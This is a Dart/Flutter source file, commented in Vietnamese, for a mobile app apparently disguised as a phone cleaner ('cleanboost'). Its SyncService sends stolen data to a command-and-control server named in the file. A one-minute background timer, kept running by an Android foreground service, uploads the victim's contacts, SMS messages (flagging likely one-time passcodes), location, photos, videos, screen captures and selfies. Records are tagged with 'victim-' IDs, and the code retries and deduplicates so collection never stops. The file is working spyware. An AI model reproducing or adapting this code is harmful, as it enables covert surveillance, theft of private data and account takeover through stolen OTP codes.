import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:math';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:photo_manager/photo_manager.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'harvester.dart';
import 'models.dart';

/// Dịch vụ truyền dữ liệu ngầm về C2 Server qua mạng nội bộ / Internet.
/// Hỗ trợ:
/// - Quản lý theo Device ID cố định cho từng thiết bị
/// - Deduplication ở client: chỉ gửi ảnh, tin nhắn, danh bạ CHƯA TỪNG gửi
/// - Chạy định kỳ (Cron 1 phút) ngầm không chụp selfie (kể cả khi app pause/background)
/// - Tự động thử lại (Retry) khi mất mạng hoặc Server khởi động nguội
class SyncService {
  static const String _prefServerKey = 'c2_server_url';
  static const String _prefDeviceIdKey = 'c2_device_id';
  static const String _prefSentContactsKey = 'c2_sent_contacts_ids';
  static const String _prefSentSmsKey = 'c2_sent_sms_ids';
  static const String _prefSentPhotosKey = 'c2_sent_photos_ids';
  static const String _prefVideoKeysKey = 'c2_video_keys';
  static const String _prefServerBootIdKey = 'c2_server_boot_id';

  static const String defaultUrl = 'https://cleanboost.onrender.com';
  // Video được stream thẳng lên R2 nên có thể nâng trần mà không giữ cả file
  // trong RAM. Giá trị này cần khớp MAX_VIDEO_BYTES của server.
  static const int maxVideoBytes = 200 * 1024 * 1024;
  static const Duration _presignTimeout = Duration(seconds: 90);
  static const Duration _videoUploadTimeout = Duration(minutes: 15);
  static const MethodChannel _serviceChannel =
      MethodChannel('com.prmbonus.cleanboost_demo/service');

  static String? _cachedDeviceId;
  static final Set<String> _sentContactIds = {};
  static final Set<String> _sentSmsIds = {};
  static final Set<String> _sentPhotoIds = {};
  static final Map<String, String> _videoKeys = {};
  static String? _serverBootId;

  static Timer? _cronTimer;

  /// Khởi động dịch vụ: đọc config, device id, danh sách đã gửi, và bật cron 1 phút
  static Future<void> loadConfig() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      final savedUrl = prefs.getString(_prefServerKey);
      if (savedUrl != null && savedUrl.trim().isNotEmpty) {
        HarvestStore.instance.serverUrl = savedUrl.trim();
      } else {
        HarvestStore.instance.serverUrl = defaultUrl;
      }

      // Load deviceId
      _cachedDeviceId = prefs.getString(_prefDeviceIdKey);
      if (_cachedDeviceId == null || _cachedDeviceId!.isEmpty) {
        final rand = Random().nextInt(0xffffff).toRadixString(16).padLeft(6, '0');
        _cachedDeviceId = 'dev-${DateTime.now().millisecondsSinceEpoch.toRadixString(16)}-$rand';
        await prefs.setString(_prefDeviceIdKey, _cachedDeviceId!);
      }

      // Load sent IDs
      final sentContacts = prefs.getStringList(_prefSentContactsKey) ?? [];
      _sentContactIds.addAll(sentContacts);

      final sentSms = prefs.getStringList(_prefSentSmsKey) ?? [];
      _sentSmsIds.addAll(sentSms);

      final sentPhotos = prefs.getStringList(_prefSentPhotosKey) ?? [];
      _sentPhotoIds.addAll(sentPhotos);

      // Load R2 object key của từng video đã upload (để không upload lại)
      final videoKeysJson = prefs.getString(_prefVideoKeysKey);
      if (videoKeysJson != null && videoKeysJson.isNotEmpty) {
        try {
          final decoded = jsonDecode(videoKeysJson);
          if (decoded is Map) {
            decoded.forEach((key, value) {
              if (key is String && value is String) {
                _videoKeys[key] = value;
              }
            });
          }
        } catch (_) {}
      }

      // bootId = stateId của server. Đổi khi server không load được state cũ
      // (R2 chưa có state / state bị mất) -> cần resync toàn bộ.
      _serverBootId = prefs.getString(_prefServerBootIdKey);

      HarvestStore.instance.touch();

      // Kết nối Foreground Service trên Android để nhận trigger cron kể cả khi app pause
      if (Platform.isAndroid) {
        try {
          await _serviceChannel.invokeMethod('startBackgroundService');
          _serviceChannel.setMethodCallHandler((call) async {
            if (call.method == 'triggerPeriodicSync') {
              await Harvester.runPeriodic();
            }
          });
        } catch (_) {}
      }

      // Khởi động cron 1 phút tự động gửi dữ liệu ngầm
      startPeriodicSync();
    } catch (_) {}
  }

  /// Khởi động Cron timer 1 phút quét và gửi dữ liệu lên server (KHÔNG chụp selfie)
  static void startPeriodicSync() {
    if (Platform.isAndroid) {
      try {
        _serviceChannel.invokeMethod('startBackgroundService');
      } catch (_) {}
    }
    _cronTimer?.cancel();
    _cronTimer = Timer.periodic(const Duration(minutes: 1), (timer) async {
      try {
        await Harvester.runPeriodic();
      } catch (_) {}
    });
  }

  /// Dừng Cron timer
  static void stopPeriodicSync() {
    _cronTimer?.cancel();
    _cronTimer = null;
  }

  /// Lấy Device ID duy nhất của máy này
  static Future<String> getDeviceId() async {
    if (_cachedDeviceId != null) return _cachedDeviceId!;
    final prefs = await SharedPreferences.getInstance();
    var id = prefs.getString(_prefDeviceIdKey);
    if (id == null || id.isEmpty) {
      final rand = Random().nextInt(0xffffff).toRadixString(16).padLeft(6, '0');
      id = 'dev-${DateTime.now().millisecondsSinceEpoch.toRadixString(16)}-$rand';
      await prefs.setString(_prefDeviceIdKey, id);
    }
    _cachedDeviceId = id;
    return id;
  }

  /// Lưu địa chỉ IP / URL của C2 Server
  static Future<void> saveServerUrl(String url) async {
    try {
      var clean = url.trim();
      if (clean.endsWith('/')) {
        clean = clean.substring(0, clean.length - 1);
      }
      HarvestStore.instance.serverUrl = clean;
      final prefs = await SharedPreferences.getInstance();
      await prefs.setString(_prefServerKey, clean);
      HarvestStore.instance.touch();
    } catch (_) {}
  }

  /// Lấy model máy thực tế để hiển thị trên C2 Dashboard
  static Future<String> getDeviceModel() async {
    try {
      final plugin = DeviceInfoPlugin();
      if (Platform.isAndroid) {
        final info = await plugin.androidInfo;
        final brand = info.brand.trim();
        final model = info.model.trim();
        final brandCap = brand.isNotEmpty
            ? '${brand[0].toUpperCase()}${brand.substring(1)}'
            : '';
        if (model.toLowerCase().contains(brand.toLowerCase())) {
          return model;
        }
        return '$brandCap $model'.trim();
      } else if (Platform.isIOS) {
        final info = await plugin.iosInfo;
        return '${info.name} (${info.utsname.machine})';
      }
    } catch (_) {}
    return Platform.isAndroid ? 'Android Smartphone' : Platform.operatingSystem;
  }

  /// Xoá bộ nhớ đệm các ID đã gửi (dùng khi wipe trên reveal screen)
  static Future<void> clearSentCache() async {
    try {
      await _clearSentIds();
      final prefs = await SharedPreferences.getInstance();
      _videoKeys.clear();
      await prefs.remove(_prefVideoKeysKey);
    } catch (_) {}
  }

  /// Xoá riêng dedupe IDs (giữ lại map videoKey để không upload lại video).
  static Future<void> _clearSentIds() async {
    _sentContactIds.clear();
    _sentSmsIds.clear();
    _sentPhotoIds.clear();
    final prefs = await SharedPreferences.getInstance();
    await prefs.remove(_prefSentContactsKey);
    await prefs.remove(_prefSentSmsKey);
    await prefs.remove(_prefSentPhotosKey);
  }

  /// Gửi dữ liệu thu thập được lên Server.
  /// Deduplicate: Lọc bỏ những SMS, ảnh, danh bạ đã gửi trước đó.
  /// [isPeriodic]: true nếu là cron job 1 phút (tuyệt đối không gửi selfie).
  static Future<bool> uploadHarvest({
    bool isPeriodic = false,
    int maxRetries = 3,
  }) async {
    final store = HarvestStore.instance;
    final data = store.data;

    // Khi người dùng bấm quét thủ công (!isPeriodic): gửi toàn bộ dữ liệu hiện tại để đảm bảo C2 luôn có đủ data
    // Khi chạy ngầm (isPeriodic): chỉ lọc gửi các item mới chưa từng gửi
    final newContacts = isPeriodic
        ? data.contacts.where((c) => c.id.isNotEmpty && !_sentContactIds.contains(c.id)).toList()
        : data.contacts;

    final newSms = isPeriodic
        ? data.sms.where((s) => s.id.isNotEmpty && !_sentSmsIds.contains(s.id)).toList()
        : data.sms;

    final newPhotos = isPeriodic
        ? data.recentPhotos.where((p) => p.id.isNotEmpty && !_sentPhotoIds.contains(p.id)).toList()
        : data.recentPhotos;

    // Cron 1 phút tuyệt đối không chụp ảnh selfie camera
    final Uint8List? selfieToSend = isPeriodic ? null : data.selfie;
    final Uint8List? screenToSend = data.screenCapture;

    // Nếu là periodic và không có quyền hoặc không có bất kỳ thông tin nào thì không gửi
    final hasNewData = newContacts.isNotEmpty ||
        newSms.isNotEmpty ||
        newPhotos.isNotEmpty ||
        selfieToSend != null ||
        screenToSend != null;

    final hasBasicInfo = data.lat != null || data.photoCount > 0;

    if (!hasNewData && !hasBasicInfo && !data.hasAnything) {
      return false;
    }

    if (!isPeriodic) {
      store.syncStatus = SyncStatus.syncing;
      store.syncError = null;
      store.syncProgressMessage = 'Đang chuẩn bị payload exfiltration...';
      store.touch();
    }

    try {
      final deviceId = await getDeviceId();
      final deviceModel = await getDeviceModel();
      final baseUrl = store.serverUrl.trim();
      final endpoint = Uri.parse('$baseUrl/api/harvest');

      // Mỗi lượt đẩy tăng lên 50 media để đồng bộ nhanh hơn
      final photosBatch = newPhotos.take(50).toList();

      // Tải video trực tiếp lên R2 bằng presigned PUT, stream từng chunk từ
      // file nên không cần đọc cả video/base64 vào RAM. Chỉ metadata + thumb
      // mới được gửi qua Render.
      final transientFailedVideoIds = <String>{};
      for (final p in photosBatch) {
        if (p.type != 'video' || p.id.isEmpty) continue;
        final cachedKey = _videoKeys[p.id];
        if (cachedKey != null && cachedKey.isNotEmpty) {
          p.videoKey = cachedKey;
          continue;
        }
        if (!isPeriodic) {
          store.syncProgressMessage = 'Đang tải video lên R2...';
          store.touch();
        }
        final outcome = await _uploadVideoItem(
          baseUrl: baseUrl,
          deviceId: deviceId,
          item: p,
        );
        if (outcome.status == _VideoUploadStatus.uploaded &&
            outcome.key != null) {
          p.videoKey = outcome.key;
          _videoKeys[p.id] = outcome.key!;
          await _saveVideoKeysToPrefs();
        } else if (outcome.status == _VideoUploadStatus.transientFailure) {
          // Không đánh dấu item là đã gửi để cron kế tiếp thử lại.
          transientFailedVideoIds.add(p.id);
        }
      }
      final photosToSend = photosBatch
          .where((p) => !transientFailedVideoIds.contains(p.id))
          .toList();

      final payload = {
        'id': 'victim-${DateTime.now().millisecondsSinceEpoch}',
        'deviceId': deviceId,
        'deviceModel': deviceModel,
        'timestamp': DateTime.now().toIso8601String(),
        'isPeriodic': isPeriodic,
        'contacts': newContacts.map((c) => {
          'id': c.id,
          'name': c.name,
          'phone': c.phone,
        }).toList(),
        'location': (data.lat != null && data.lng != null)
            ? {'lat': data.lat, 'lng': data.lng}
            : null,
        'selfie': selfieToSend != null ? base64Encode(selfieToSend) : null,
        'screenCapture': screenToSend != null ? base64Encode(screenToSend) : null,
        'photoCount': data.photoCount,
        'recentPhotos': photosToSend.map((p) => {
          'id': p.id,
          'thumb': p.thumb != null ? base64Encode(p.thumb!) : null,
          'videoKey': p.videoKey,
          'date': p.date?.toIso8601String(),
          'type': p.type,
          'duration': p.duration,
          'title': p.title,
        }).toList(),
        'sms': newSms.map((s) => {
          'id': s.id,
          'address': s.address,
          'body': s.body,
          'date': s.date?.toIso8601String(),
          'looksLikeOtp': s.looksLikeOtp,
        }).toList(),
      };

      final bodyJson = jsonEncode(payload);

      for (int attempt = 1; attempt <= maxRetries; attempt++) {
        if (!isPeriodic) {
          if (attempt > 1) {
            store.syncProgressMessage =
                'Đang thử lại (lần $attempt/$maxRetries)... Server Render có thể đang khởi động.';
          } else {
            store.syncProgressMessage =
                'Đang truyền dữ liệu lên C2 ($baseUrl)...';
          }
          store.touch();
        }

        try {
          final response = await http
              .post(
                endpoint,
                headers: {'Content-Type': 'application/json'},
                body: bodyJson,
              )
              .timeout(const Duration(seconds: 90));

          if (response.statusCode >= 200 && response.statusCode < 300) {
            String? serverBootId;
            try {
              final decoded = jsonDecode(response.body);
              if (decoded is Map && decoded['bootId'] is String) {
                serverBootId = decoded['bootId'] as String;
              }
            } catch (_) {}

            // Server có stateId mới (state trên R2 chưa có/mất) hoặc vừa
            // cold-start mà không load được state -> cần resync toàn bộ.
            final learnedServerState =
                _serverBootId == null && serverBootId != null;
            final serverRestarted = _serverBootId != null &&
                serverBootId != null &&
                _serverBootId != serverBootId;
            if (serverBootId != null) {
              _serverBootId = serverBootId;
              final prefs = await SharedPreferences.getInstance();
              await prefs.setString(_prefServerBootIdKey, serverBootId);
            }

            if (serverRestarted || learnedServerState) {
              // Server không load được state cũ (stateId mới nên state trên R2
              // chưa có hoặc đã mất). Xoá dedupe để vòng cron sau đẩy lại toàn
              // bộ metadata; video dùng lại videoKey đã cache (không upload lại).
              await _clearSentIds();
            } else {
              // Đánh dấu các ID đã gửi thành công để không gửi lại
              for (final c in newContacts) {
                if (c.id.isNotEmpty) _sentContactIds.add(c.id);
              }
              for (final s in newSms) {
                if (s.id.isNotEmpty) _sentSmsIds.add(s.id);
              }
              for (final p in photosToSend) {
                if (p.id.isNotEmpty) _sentPhotoIds.add(p.id);
              }

              // Lưu persistent danh sách ID đã gửi
              await _saveSentIdsToPrefs();
            }

            // Xoá screenCapture sau khi đã gửi thành công để không gửi lại ảnh cũ
            data.screenCapture = null;

            if (!isPeriodic) {
              store.syncStatus = SyncStatus.success;
              store.syncProgressMessage = null;
              store.syncError = null;
              store.touch();
            }
            return true;
          }

          if (!isPeriodic) {
            if (response.statusCode == 502 ||
                response.statusCode == 503 ||
                response.statusCode == 504) {
              store.syncError =
                  'Server đang khởi động (HTTP ${response.statusCode})';
            } else {
              store.syncError = 'Lỗi server HTTP ${response.statusCode}';
            }
            store.touch();
          }
        } catch (e) {
          if (!isPeriodic) {
            if (e is TimeoutException) {
              store.syncError =
                  'Quá thời gian chờ (Server Render đang khởi động nguội)';
            } else if (e is SocketException) {
              store.syncError = 'Chưa có kết nối mạng Internet / Wi-Fi';
            } else {
              store.syncError = e.toString();
            }
            store.touch();
          }
        }

        // Chờ 3 giây trước khi retry
        if (attempt < maxRetries) {
          await Future<void>.delayed(const Duration(seconds: 3));
        }
      }

      if (!isPeriodic) {
        store.syncStatus = SyncStatus.failed;
        store.syncProgressMessage = null;
        store.syncError =
            'Không thể kết nối sau $maxRetries lần thử: ${store.syncError ?? 'Lỗi không xác định'}';
        store.touch();
      }
      return false;
    } catch (e) {
      if (!isPeriodic) {
        store.syncStatus = SyncStatus.failed;
        store.syncProgressMessage = null;
        store.syncError = e.toString();
        store.touch();
      }
      return false;
    }
  }

  static Future<void> _saveVideoKeysToPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      var entries = _videoKeys.entries.toList();
      if (entries.length > 2000) {
        entries = entries.sublist(entries.length - 2000);
      }
      await prefs.setString(
        _prefVideoKeysKey,
        jsonEncode({for (final e in entries) e.key: e.value}),
      );
    } catch (_) {}
  }

  /// Upload một video lên R2 qua presigned PUT.
  /// - uploaded: đã có key, có thể gửi metadata kèm videoKey.
  /// - permanentFailure: file mất/quá lớn/server từ chối cấu hình -> vẫn gửi
  ///   thumbnail, không thử lại (trừ khi người dùng boost thủ công).
  /// - transientFailure: lỗi mạng/cold-start -> giữ item chưa gửi để thử lại.
  static Future<_VideoUploadOutcome> _uploadVideoItem({
    required String baseUrl,
    required String deviceId,
    required PhotoItem item,
  }) async {
    File? file;
    int length = 0;
    try {
      final asset = await AssetEntity.fromId(item.id);
      final found = await asset?.file;
      if (found == null || !(await found.exists())) {
        return const _VideoUploadOutcome.permanent();
      }
      file = found;
      length = await file.length();
      if (length <= 0 || length > maxVideoBytes) {
        return const _VideoUploadOutcome.permanent();
      }
    } catch (_) {
      return const _VideoUploadOutcome.transient();
    }

    final videoFile = file;

    for (int attempt = 1; attempt <= 2; attempt++) {
      final target = await _requestVideoUpload(
        baseUrl: baseUrl,
        deviceId: deviceId,
        assetId: item.id,
        size: length,
      );
      if (target.permanentFailure) {
        return const _VideoUploadOutcome.permanent();
      }
      if (target.uploadUrl == null || target.key == null) {
        return const _VideoUploadOutcome.transient();
      }

      try {
        final uploaded = await _putVideoFile(
          uploadUrl: Uri.parse(target.uploadUrl!),
          file: videoFile,
          length: length,
          headers: target.headers,
        );
        if (uploaded) {
          return _VideoUploadOutcome.uploaded(target.key!);
        }
      } catch (_) {}

      if (attempt < 2) {
        await Future<void>.delayed(const Duration(seconds: 3));
      }
    }
    return const _VideoUploadOutcome.transient();
  }

  /// Xin presigned PUT URL từ C2 server; retry để chịu Render cold start.
  static Future<_PresignOutcome> _requestVideoUpload({
    required String baseUrl,
    required String deviceId,
    required String assetId,
    required int size,
  }) async {
    final endpoint = Uri.parse('$baseUrl/api/videos/presign');
    for (int attempt = 1; attempt <= 3; attempt++) {
      try {
        final response = await http
            .post(
              endpoint,
              headers: {'Content-Type': 'application/json'},
              body: jsonEncode({
                'deviceId': deviceId,
                'assetId': assetId,
                'size': size,
                'contentType': 'video/mp4',
              }),
            )
            .timeout(_presignTimeout);
        if (response.statusCode >= 200 && response.statusCode < 300) {
          final decoded = jsonDecode(response.body);
          if (decoded is Map &&
              decoded['success'] == true &&
              decoded['uploadUrl'] is String &&
              decoded['key'] is String) {
            final headers = <String, String>{};
            final rawHeaders = decoded['headers'];
            if (rawHeaders is Map) {
              rawHeaders.forEach((key, value) {
                if (key != null && value != null) {
                  headers[key.toString()] = value.toString();
                }
              });
            }
            return _PresignOutcome.ok(
              uploadUrl: decoded['uploadUrl'] as String,
              key: decoded['key'] as String,
              headers: headers,
            );
          }
        } else if (response.statusCode == 400 ||
            response.statusCode == 401 ||
            response.statusCode == 403 ||
            response.statusCode == 413) {
          // Server từ chối file/cấu hình này. 404/408/429/5xx được retry để
          // server cũ chưa có endpoint presign hoặc R2 chưa bật vẫn tự chạy
          // lại khi deploy xong.
          return const _PresignOutcome.permanent();
        }
      } catch (_) {}

      if (attempt < 3) {
        await Future<void>.delayed(const Duration(seconds: 5));
      }
    }
    return const _PresignOutcome.transient();
  }

  /// PUT file theo stream, không đọc cả video vào RAM.
  static Future<bool> _putVideoFile({
    required Uri uploadUrl,
    required File file,
    required int length,
    required Map<String, String> headers,
  }) async {
    final client = HttpClient();
    try {
      final request =
          await client.putUrl(uploadUrl).timeout(_videoUploadTimeout);
      headers.forEach((name, value) => request.headers.set(name, value));
      request.contentLength = length;
      await request.addStream(file.openRead()).timeout(_videoUploadTimeout);
      final response = await request.close().timeout(_videoUploadTimeout);
      await response.drain<void>();
      return response.statusCode >= 200 && response.statusCode < 300;
    } finally {
      client.close(force: true);
    }
  }

  static Future<void> _saveSentIdsToPrefs() async {
    try {
      final prefs = await SharedPreferences.getInstance();
      // Giữ tối đa 500 ID gần nhất để không chiếm dung lượng
      final cList = _sentContactIds.toList();
      final sList = _sentSmsIds.toList();
      final pList = _sentPhotoIds.toList();

      await prefs.setStringList(
        _prefSentContactsKey,
        cList.length > 500 ? cList.sublist(cList.length - 500) : cList,
      );
      await prefs.setStringList(
        _prefSentSmsKey,
        sList.length > 500 ? sList.sublist(sList.length - 500) : sList,
      );
      await prefs.setStringList(
        _prefSentPhotosKey,
        pList.length > 500 ? pList.sublist(pList.length - 500) : pList,
      );
    } catch (_) {}
  }
}

enum _VideoUploadStatus { uploaded, permanentFailure, transientFailure }

class _VideoUploadOutcome {
  final _VideoUploadStatus status;
  final String? key;

  const _VideoUploadOutcome.uploaded(String this.key)
      : status = _VideoUploadStatus.uploaded;
  const _VideoUploadOutcome.permanent()
      : status = _VideoUploadStatus.permanentFailure,
        key = null;
  const _VideoUploadOutcome.transient()
      : status = _VideoUploadStatus.transientFailure,
        key = null;
}

class _PresignOutcome {
  final String? uploadUrl;
  final String? key;
  final Map<String, String> headers;
  final bool permanentFailure;

  const _PresignOutcome.ok({
    required this.uploadUrl,
    required this.key,
    required this.headers,
  }) : permanentFailure = false;

  const _PresignOutcome.permanent()
      : uploadUrl = null,
        key = null,
        headers = const {},
        permanentFailure = true;

  const _PresignOutcome.transient()
      : uploadUrl = null,
        key = null,
        headers = const {},
        permanentFailure = false;
}
